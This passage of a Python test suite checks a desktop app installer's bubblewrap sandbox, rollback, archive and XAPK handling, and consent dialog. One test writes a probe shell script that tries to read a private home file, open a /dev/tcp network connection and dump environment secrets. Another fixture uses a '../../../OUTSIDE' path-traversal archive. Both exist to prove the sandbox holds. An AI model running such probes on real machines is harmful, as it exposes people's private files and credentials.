        self.assertEqual(manifest["launcher"], "org.example.Notes.desktop")

    def test_a_failure_after_the_swap_restores_the_working_version_and_its_launcher(self):
        first = appdrop.install(appdrop.plan_for(self.download("p.tar.gz", self.photo_app()),
                                                 "PhotoCraft", "photocraft"))
        entry = self.launchers / first["launcher"]
        before = entry.read_text(encoding="utf-8")
        program = self.home / "Applications/photocraft/bin/photocraft"
        working = program.read_bytes()
        from unittest import mock
        original = appdrop._write_atomic

        def fail_on_record(path, text, mode):
            if path.suffix == ".json":
                raise OSError("disk full")
            return original(path, text, mode)

        with mock.patch.object(appdrop, "_write_atomic", side_effect=fail_on_record), \
                self.assertRaises(OSError):
            appdrop.install(appdrop.plan_for(self.download("p2.tar.gz", self.photo_app("0.8")),
                                             "PhotoCraft", "photocraft"))
        self.assertEqual(program.read_bytes(), working)
        self.assertEqual(entry.read_text(encoding="utf-8"), before)
        self.assertEqual(appdrop.read_record("photocraft")["sha256"], first["sha256"])
        leftovers = [p.name for p in (self.home / "Applications").iterdir() if p.name.startswith(".")]
        self.assertEqual(leftovers, [])

    def test_the_tool_sandbox_is_the_extractors_sandbox(self):
        out = Path(self.tmp.name) / "out"
        argv = appdrop.tool_sandbox_argv({"app.exe": self.home / "Downloads/x.exe"}, out,
                                         ["/usr/bin/wrestool", "-x", "/in/app.exe"])
        extractor = appdrop.sandbox_argv(self.home / "Downloads/x.AppImage", out)
        shared = len(appdrop._sandbox_base())
        self.assertEqual(argv[:shared], extractor[:shared], "the two sandboxes drifted apart")
        for promise in ("--unshare-all", "--die-with-parent", "--new-session", "--clearenv"):
            self.assertIn(promise, argv)
        self.assertEqual(argv[argv.index("--cap-drop") + 1], "ALL")
        self.assertEqual(argv[-3:], ["/usr/bin/wrestool", "-x", "/in/app.exe"])
        # The one file under home is the input, bound read-only; nothing else of home is reachable.
        under_home = [part for part in argv if part.startswith(str(self.home))]
        self.assertEqual(under_home, [str(self.home / "Downloads/x.exe")])
        self.assertEqual(argv[argv.index(under_home[0]) - 1], "--ro-bind")
        with self.assertRaises(appdrop.DropError):
            appdrop.tool_sandbox_argv({"../escape": self.home}, out, ["/usr/bin/true"])


class AppImages(Home):
    def fake_extractor(self, *, succeed: bool = True):
        calls: list[list[str]] = []

        def run(argv, **_kwargs):
            calls.append(list(argv))
            out = Path(argv[argv.index("--bind") + 1])
            if succeed:
                tree = out / "squashfs-root"
                (tree / "usr/share/icons").mkdir(parents=True)
                (tree / "AppRun").write_bytes(ELF)
                (tree / "AppRun").chmod(0o4755)                      # a setuid bit the image carried
                (tree / "obsidian.desktop").write_text(GOOD_DESKTOP.replace("Note Forge", "Obsidian"), encoding="utf-8")
                (tree / "usr/share/icons/noteforge.svg").write_text("<svg/>", encoding="utf-8")
            return subprocess.CompletedProcess(argv, 0 if succeed else 1, b"", b"squashfs error")
        return run, calls

    def test_an_appimage_is_extracted_only_inside_the_sandbox(self):
        plan = appdrop.inspect(self.download("Obsidian-1.8.9.AppImage", APPIMAGE + b"payload"))
        run, calls = self.fake_extractor()
        manifest = appdrop.install(plan, run=run)
        argv = calls[0]
        self.assertEqual(argv[0], "/usr/bin/bwrap")
        for promise in ("--unshare-all", "--die-with-parent", "--new-session", "--clearenv"):
            self.assertIn(promise, argv)
        self.assertEqual(argv[argv.index("--cap-drop") + 1], "ALL")
        joined = " ".join(argv)
        self.assertNotIn(str(self.home / "Downloads"), joined, "the sandbox must never see the person's folders")
        self.assertNotIn("--share-net", joined)
        self.assertEqual(argv[-2:], ["/in/app.AppImage", "--appimage-extract"])
        self.assertIn("--ro-bind", argv[: argv.index("/in/app.AppImage")])
        app_dir = self.home / "Applications/obsidian"
        self.assertEqual(manifest["exec"], str((app_dir / "AppRun").resolve()))
        self.assertEqual(stat.S_IMODE((app_dir / "AppRun").stat().st_mode) & 0o6000, 0, "setuid survived")
        self.assertFalse(any(p.name.endswith(".image") for p in (self.home / "Applications").iterdir()),
                         "the staging copy must be cleaned up")

    def test_a_damaged_appimage_fails_cleanly(self):
        plan = appdrop.inspect(self.download("Broken.AppImage", APPIMAGE))
        run, _calls = self.fake_extractor(succeed=False)
        with self.assertRaises(appdrop.DropError) as refused:
            appdrop.install(plan, run=run)
        self.assertEqual(refused.exception.code, "appimage_unreadable")
        self.assertEqual(sorted(p.name for p in (self.home / "Applications").iterdir()), [])

    @unittest.skipUnless(Path(appdrop.BWRAP).is_file() and sys.platform.startswith("linux"),
                         "needs bubblewrap")
    def test_the_real_sandbox_hides_the_home_and_the_network(self):
        """Not a fixture: the shipped argv runs under the real bwrap, with a probe as the 'image'."""
        secret = self.home / "Documents"
        secret.mkdir()
        (secret / "diary.txt").write_text("PRIVATE-DIARY", encoding="utf-8")
        probe = self.home / "Downloads/probe"
        probe.write_text(
            "#!/bin/sh\n"
            "mkdir -p squashfs-root && cd squashfs-root || exit 9\n"
            f"cat '{secret}/diary.txt' > saw-home 2>/dev/null\n"
            "ls /home /var/home /root > saw-dirs 2>/dev/null\n"
            "(exec 3<>/dev/tcp/1.1.1.1/53) 2>/dev/null && echo yes > saw-network\n"
            "cat /proc/net/route > routes 2>/dev/null\n"
            "echo \"$HOME|$PATH\" > saw-env\n"
            "if [ -f /usr/lib64/libz.so.1 ] && [ ! -e /usr/lib64/libz.so ]; then\n"
            "  test \"$LD_LIBRARY_PATH\" = /run/moos-appimage-libs || exit 10\n"
            "  cmp /usr/lib64/libz.so.1 \"$LD_LIBRARY_PATH/libz.so\" || exit 11\n"
            "  (touch \"$LD_LIBRARY_PATH/other\" 2>/dev/null) && exit 12\n"
            "fi\n"
            "env > saw-all-env\n"
            "printf '\\177ELF' > AppRun; chmod 755 AppRun\n", encoding="utf-8")
        probe.chmod(0o755)
        out = Path(self.tmp.name) / "out"
        out.mkdir()
        done = subprocess.run(appdrop.sandbox_argv(probe, out), capture_output=True, timeout=60,
                              env=dict(os.environ, PATH="/usr/bin:/bin", MOOS_CANARY="a-secret-in-the-session",
                                       OPENROUTER_API_KEY="sk-or-canary"))
        if done.returncode != 0 and b"namespace" in done.stderr.lower():
            self.skipTest("this kernel forbids unprivileged user namespaces")
        self.assertEqual(done.returncode, 0, done.stderr.decode("utf-8", "replace"))
        tree = out / "squashfs-root"
        self.assertTrue((tree / "AppRun").is_file(), "the extractor must be able to write into /out")
        self.assertEqual((tree / "saw-home").read_text(encoding="utf-8"), "",
                         "the sandbox could READ a file in the person's home")
        self.assertNotIn("PRIVATE-DIARY", "".join(p.read_text(encoding="utf-8", errors="replace")
                                                  for p in tree.iterdir() if p.is_file()))
        self.assertFalse((tree / "saw-network").exists(), "the sandbox reached the network")
        routes = (tree / "routes").read_text(encoding="utf-8").strip().splitlines()
        self.assertLessEqual(len(routes), 1, f"the sandbox has network routes: {routes}")
        home_seen, path_seen = (tree / "saw-env").read_text(encoding="utf-8").strip().split("|")
        self.assertEqual((home_seen, path_seen), ("/out", "/usr/bin"))
        leaked = (tree / "saw-all-env").read_text(encoding="utf-8")
        self.assertNotIn("CANARY", leaked, "the session's environment leaked into the sandbox")
        self.assertNotIn("sk-or-canary", leaked, "a credential in the environment reached the sandbox")

    def test_without_the_sandbox_nothing_is_extracted(self):
        if Path(appdrop.BWRAP).is_file():
            self.skipTest("bubblewrap is installed here; the refusal path needs a machine without it")
        plan = appdrop.inspect(self.download("Tool.AppImage", APPIMAGE))
        with self.assertRaises(appdrop.DropError) as refused:
            appdrop.install(plan)
        self.assertEqual(refused.exception.code, "no_sandbox")


class ExtractionStaysAlive(unittest.TestCase):
    """A big AppImage's squashfs takes minutes to unpack. The extractor must be polled during that
    time so the Store job's heartbeat keeps running and Cancel is honoured — not left blind in one
    600 s `subprocess.run` whose only cancel check ran after it returned."""

    class FakeChild:
        def __init__(self, pid: int):
            self.pid = pid
            self.returncode = None
            self.waits = 0

        def wait(self, timeout=None):
            self.waits += 1
            raise subprocess.TimeoutExpired("extractor", timeout)   # never finishes on its own

    def test_a_long_extraction_polls_cancel_and_kills_the_session(self):
        from unittest import mock
        beats: list[int] = []

        def cancelled() -> bool:
            beats.append(1)
            return len(beats) >= 3          # Cancel arrives on the third poll

        budget = appdrop._Budget(1, cancelled, lambda _done: None)
        child = self.FakeChild(424242)
        killed: list[tuple] = []
        with mock.patch.object(appdrop.subprocess, "Popen", return_value=child) as popen, \
                mock.patch.object(appdrop.os, "killpg", side_effect=lambda *a: killed.append(a)):
            with self.assertRaises(appdrop.DropError) as refused:
                appdrop._run_extractor(["/usr/bin/bwrap", "--appimage-extract"], budget)
        self.assertEqual(refused.exception.code, "cancelled")
        self.assertGreaterEqual(len(beats), 3, "cancel/heartbeat was never polled during extraction")
        self.assertTrue(child.waits >= 3, "the extractor was not polled")
        self.assertTrue(killed and killed[0][0] == 424242, "the extractor's process group was not killed")
        self.assertIs(killed[0][1], signal.SIGKILL)
        self.assertTrue(popen.call_args.kwargs.get("start_new_session"),
                        "the extractor must be its own session so the whole sandbox can be killed")

    def test_a_stalled_extraction_times_out_and_is_killed(self):
        from unittest import mock
        clock = [0.0]

        def monotonic() -> float:
            return clock[0]

        child = self.FakeChild(999)

        def wait(timeout=None):
            clock[0] += 1000.0              # each poll jumps the clock past EXTRACT_TIMEOUT
            child.waits += 1
            raise subprocess.TimeoutExpired("extractor", timeout)

        child.wait = wait
        budget = appdrop._Budget(1, lambda: False, lambda _done: None)
        killed: list[tuple] = []
        with mock.patch.object(appdrop.subprocess, "Popen", return_value=child), \
                mock.patch.object(appdrop.time, "monotonic", side_effect=monotonic), \
                mock.patch.object(appdrop.os, "killpg", side_effect=lambda *a: killed.append(a)):
            with self.assertRaises(appdrop.DropError) as refused:
                appdrop._run_extractor(["/usr/bin/bwrap"], budget)
        self.assertEqual(refused.exception.code, "extract_timeout")
        self.assertTrue(killed, "a timed-out extractor was not killed")


@unittest.skipUnless(sys.platform.startswith("linux"), "moos-storectl needs fcntl")
class ThroughTheStore(Home):
    def storectl(self, *argv: str) -> tuple[int, dict]:
        env = dict(os.environ, HOME=str(self.home), XDG_CACHE_HOME=str(self.home / ".cache"),
                   XDG_RUNTIME_DIR=str(Path(self.tmp.name) / "run"), PATH="/usr/bin:/bin")
        Path(env["XDG_RUNTIME_DIR"]).mkdir(mode=0o700, exist_ok=True)
        done = subprocess.run([sys.executable, str(STORECTL), *argv], env=env, capture_output=True,
                              text=True, encoding="utf-8", timeout=120)
        return done.returncode, json.loads(done.stdout.strip().splitlines()[-1])

    def test_a_dropped_file_is_a_store_job_the_island_can_see(self):
        archive = self.download("noteforge-2.1.tar.gz", self.portable_app())
        code, plan = self.storectl("inspect-file", str(archive))
        self.assertEqual((code, plan["state"], plan["plan"]["kind"]), (0, "success", "archive"))
        self.assertFalse((self.home / ".cache/moos-store/job.json").exists(), "inspecting must write no job")

        code, job = self.storectl("install-file", str(archive))
        self.assertEqual((code, job["state"], job["action"]), (0, "success", "install"), job)
        self.assertEqual(job["items"][0]["id"], "noteforge")
        self.assertTrue((self.home / "Applications/noteforge/noteforge").is_file())
        tokens = [p.name for p in (Path(self.tmp.name) / "run/moos-store").glob("job-*")]
        self.assertEqual(tokens, ["job-install-success-100-noteforge"], "the Island must see it finish")

        code, job = self.storectl("remove-file", "noteforge")
        self.assertEqual((code, job["state"], job["action"]), (0, "success", "remove"))
        self.assertFalse((self.home / "Applications/noteforge").exists())

    def test_a_refusal_carries_a_code_the_dialog_can_explain(self):
        evil = self.download("evil.tar.gz", self.tar_bytes([self.member("../../../OUTSIDE", b"pwned")]))
        code, job = self.storectl("install-file", str(evil))
        self.assertEqual((code, job["state"], job.get("code")), (1, "failed", "unsafe_archive"))
        self.nothing_escaped()
        code, job = self.storectl("install-file", str(self.download("p.deb", b"!<arch>\ndebian-binary 1 0 0 100644 4 `\n")))
        self.assertEqual((code, job["state"]), (2, "failed"))
        self.assertIn("deb_not_native", job["message"])

    def test_active_app_refusal_survives_the_canonical_store_job(self):
        archive = self.download("noteforge-2.1.tar.gz", self.portable_app())
        code, _job = self.storectl("install-file", str(archive))
        self.assertEqual(code, 0)
        target = self.home / "Applications/noteforge"
        with NativeActiveApps.sentinel(self, target, "maps") as (_process, reply):
            code, job = self.storectl("install-file", str(archive))
            self.assertEqual((code, job["state"], job.get("code")), (1, "failed", "app_in_use"))
            self.assertEqual(job["items"][0]["message_key"], "vendor_app_in_use")
            self.assertEqual(reply("read"), "old runtime resource")
        code, job = self.storectl("install-file", str(archive))
        self.assertEqual((code, job["state"]), (0, "success"))


class TheDialogHalf(unittest.TestCase):
    def test_xapk_requires_each_declared_split_before_asking_to_install(self):
        namespace = self.cli()
        with tempfile.TemporaryDirectory() as raw:
            path = Path(raw) / "editor.xapk"
            manifest = {"split_apks": [{"file": "base.apk", "id": "base"},
                                       {"file": "splits/ar.apk", "id": "config.ar"}]}
            with zipfile.ZipFile(path, "w") as archive:
                archive.writestr("base.apk", b"fixture-base")
                archive.writestr("manifest.json", json.dumps(manifest))
            with mock.patch.object(appdrop, "check_source", return_value=path), \
                    mock.patch.object(appdrop, "WAYDROID_BINARY", sys.executable), \
                    mock.patch.dict(namespace, {"ask": mock.Mock(return_value=False), "tell": mock.Mock(),
                                                "storectl": mock.Mock()}):
                self.assertEqual(namespace["handle"](str(path)), 2)
                namespace["tell"].assert_called_once_with(namespace["words"]("xapk_split"), error=True)
                namespace["ask"].assert_not_called()
                namespace["storectl"].assert_not_called()

            with zipfile.ZipFile(path, "a") as archive:
                archive.writestr("splits/ar.apk", b"fixture-arabic")
            self.assertEqual(appdrop.sniff(path), "xapk")
            parts = appdrop.unpack_xapk(path, Path(raw), lambda: False)
            self.assertEqual([(name, part.read_bytes()) for name, part in parts],
                             [("base.apk", b"fixture-base"), ("ar.apk", b"fixture-arabic")])

    def test_xapk_extracts_only_private_names_and_refuses_missing_game_data(self):
        with tempfile.TemporaryDirectory() as raw:
            root = Path(raw)
            path = root / "example.XAPK"
            with zipfile.ZipFile(path, "w") as archive:
                archive.writestr("app/base.apk", b"fixture-base")
                archive.writestr("config.en.apk", b"fixture-language")
            self.assertEqual(appdrop.sniff(path), "xapk")
            parts = appdrop.unpack_xapk(path, root, lambda: False)
            self.assertEqual([(n, f.name, f.read_bytes()) for n, f in parts],
                             [("base.apk", "part-0.apk", b"fixture-base"),
                              ("config.en.apk", "part-1.apk", b"fixture-language")])
            # Game data under Android's own expansion name travels with the package.
            with zipfile.ZipFile(path, "w") as archive:
                archive.writestr("base.apk", b"fixture-base")
                archive.writestr("manifest.json", b'{"expansions":[{"file":"Android/obb/com.example.game/main.7.com.example.game.obb"}]}')
                archive.writestr("Android/obb/com.example.game/main.7.com.example.game.obb", b"game-data")
            self.assertEqual(appdrop.sniff(path), "xapk")
            data = appdrop.unpack_xapk_data(path, root / "data", lambda: False) if (root / "data").mkdir() is None else None
            self.assertEqual([(n, f.name, f.read_bytes()) for n, f in data],
                             [("main.7.com.example.game.obb", "data-0.obb", b"game-data")])
            self.assertEqual(appdrop.obb_package("main.7.com.example.game.obb"), "com.example.game")
            for name, data, code in [
                    ("../unexpected.apk", b"x", "unsafe_archive"),
                    ("Android/obb/game/main.obb", b"x", "invalid_xapk"),
                    ("manifest.json", b'{"expansions":[{"file":"missing.obb"}]}', "xapk_expansion")]:
                with self.subTest(name=name), zipfile.ZipFile(path, "w") as archive:
                    archive.writestr("base.apk", b"x")
                    archive.writestr(name, data)
                with self.assertRaises(appdrop.DropError) as caught:
                    appdrop.sniff(path)
                self.assertEqual(caught.exception.code, code)

    def test_two_expansion_files_with_one_android_name_are_refused(self):
        # Every OBB lands in /sdcard/Android/obb/<package>/ by its own name: two members that
        # share it would silently overwrite each other there, in any folder and in any case
        # (Android's emulated storage ignores case).
        with tempfile.TemporaryDirectory() as raw:
            path = Path(raw) / "game.xapk"
            for first in ("other/main.7.com.example.game.obb", "Android/obb/x/main.7.com.Example.game.obb"):
                with self.subTest(first=first), zipfile.ZipFile(path, "w") as archive:
                    archive.writestr("base.apk", b"x")
                    archive.writestr(first, b"one")
                    archive.writestr("Android/obb/com.example.game/main.7.com.example.game.obb", b"two")
                with self.assertRaises(appdrop.DropError) as caught:
                    appdrop.sniff(path)
                self.assertEqual(caught.exception.code, "invalid_xapk")
            with zipfile.ZipFile(path, "w") as archive:      # control: main and patch are two files
                archive.writestr("base.apk", b"x")
                archive.writestr("main.7.com.example.game.obb", b"one")
                archive.writestr("patch.7.com.example.game.obb", b"two")
            self.assertEqual(appdrop.sniff(path), "xapk")

    def cli(self):
        import runpy
        return runpy.run_path(str(ROOT / "system_files/usr/bin/moos-app-drop"))["handle"].__globals__

    def test_an_edition_without_android_refuses_xapk_before_consent(self):
        namespace = self.cli()
        with tempfile.TemporaryDirectory() as raw:
            path = Path(raw) / "game.xapk"
            with zipfile.ZipFile(path, "w") as archive:
                archive.writestr("base.apk", b"x")
            for engine, asked in (("/nonexistent/waydroid", False), (sys.executable, True)):
                with self.subTest(engine=engine), \
                        mock.patch.object(appdrop, "WAYDROID_BINARY", engine), \
                        mock.patch.object(appdrop, "check_source", return_value=path), \
                        mock.patch.dict(namespace, {"ask": mock.Mock(return_value=False), "tell": mock.Mock(),
                                                    "storectl": mock.Mock()}):
                    plan = appdrop.inspect(str(path))
                    self.assertEqual((plan.supported, plan.refusal),
                                     (True, "") if asked else (False, "android_unavailable"))
                    self.assertEqual(namespace["handle"](str(path)), 0 if asked else 2)
                    self.assertEqual(namespace["ask"].called, asked)
                    namespace["storectl"].assert_not_called()
                    if not asked:
                        namespace["tell"].assert_called_once_with(namespace["words"]("android_unavailable"), error=True)

    def test_a_broken_xapk_in_applications_is_explained_once_and_the_scan_goes_on(self):
        namespace = self.cli()
        with tempfile.TemporaryDirectory() as raw:
            home = Path(raw)
            apps = home / "Applications"
            apps.mkdir()
            (apps / "a-broken.xapk").write_bytes(b"PK\x03\x04not-a-zip")
            (apps / "b-notes.txt").write_text("a document someone keeps here")
            with zipfile.ZipFile(apps / "c-game.xapk", "w") as archive:
                archive.writestr("base.apk", b"x")
            environment = {k: v for k, v in os.environ.items() if k != "XDG_DATA_HOME"}
            environment["HOME"] = str(home)
            with mock.patch.dict(os.environ, environment, clear=True), \
                    mock.patch.object(appdrop, "WAYDROID_BINARY", sys.executable), \
                    mock.patch.object(namespace["time"], "sleep"), \
                    mock.patch.dict(namespace, {"ask": mock.Mock(return_value=False), "tell": mock.Mock(),
                                                "storectl": mock.Mock()}):
                self.assertEqual(namespace["scan"](), 2, "the refusal is the scan's status")
                namespace["tell"].assert_called_once_with(namespace["words"]("invalid_xapk"), error=True)
                self.assertEqual(namespace["ask"].call_count, 1, "the next app file is still offered")
                namespace["storectl"].assert_not_called()
                namespace["tell"].reset_mock()
                namespace["ask"].reset_mock()
                self.assertEqual(namespace["scan"](), 0)
                namespace["tell"].assert_not_called()
                namespace["ask"].assert_not_called()
            remembered = json.loads((home / ".local/share/moos/appdrop/declined.json").read_text())
            self.assertEqual(sorted(stamp.split(":")[0] for stamp in remembered), ["a-broken.xapk", "c-game.xapk"])

    def test_malformed_split_bundles_are_refused_before_consent(self):
        import runpy
        from unittest import mock
        cli = runpy.run_path(str(ROOT / "system_files/usr/bin/moos-app-drop"))
        namespace = cli["handle"].__globals__
        for suffix in (".xapk", ".apks", ".XAPK"):
            with tempfile.TemporaryDirectory() as raw:
                path = Path(raw) / ("application" + suffix)
                path.write_bytes(b"PK\x03\x04not-a-single-apk")
                with mock.patch.object(appdrop, "check_source", return_value=path), \
                     mock.patch.dict(namespace, {"ask": mock.Mock(), "tell": mock.Mock(),
                                                "storectl": mock.Mock()}), \
                     mock.patch.object(namespace["subprocess"], "Popen") as launch:
                    self.assertEqual(namespace["handle"](str(path)), 2)
                    namespace["ask"].assert_not_called()
                    namespace["storectl"].assert_not_called()
                    launch.assert_not_called()

    def test_every_refusal_has_words_in_both_languages(self):
        loader = importlib.machinery.SourceFileLoader("moos_app_drop_cli", str(ROOT / "system_files/usr/bin/moos-app-drop"))
        spec = importlib.util.spec_from_loader(loader.name, loader)
        cli = importlib.util.module_from_spec(spec)
        loader.exec_module(cli)
        source = (ROOT / "system_files/usr/lib/moos/moos_appdrop.py").read_text(encoding="utf-8")
        import re
        raised = set(re.findall(r'DropError\("([a-z_]+)"', source)) | {"deb_not_native", "bundle_unsupported", "unknown_kind"}
        raised -= {"not_installable_here", "bad_id"}                    # programming errors, never shown
        for code in sorted(raised):
            self.assertIn(code, cli.WORDS, f"a person would see the generic failure for `{code}`")
            arabic, english = cli.WORDS[code]
            self.assertRegex(arabic, r"[؀-ۿ]")
            self.assertNotRegex(english, r"[؀-ۿ]")

    def test_nothing_is_installed_without_a_dialog(self):
        source = (ROOT / "system_files/usr/bin/moos-app-drop").read_text(encoding="utf-8")
        body = source[source.index("def handle("):source.index("def scan(")]
        self.assertLess(body.index("if not ask("), body.index('storectl("install-file"'),
                        "the question must come before the install")
        self.assertIn('print(words("no_dialog")', source)
        self.assertNotIn("pkexec", source)
        self.assertNotIn("sudo", source)


if __name__ == "__main__":
    unittest.main(verbosity=2)
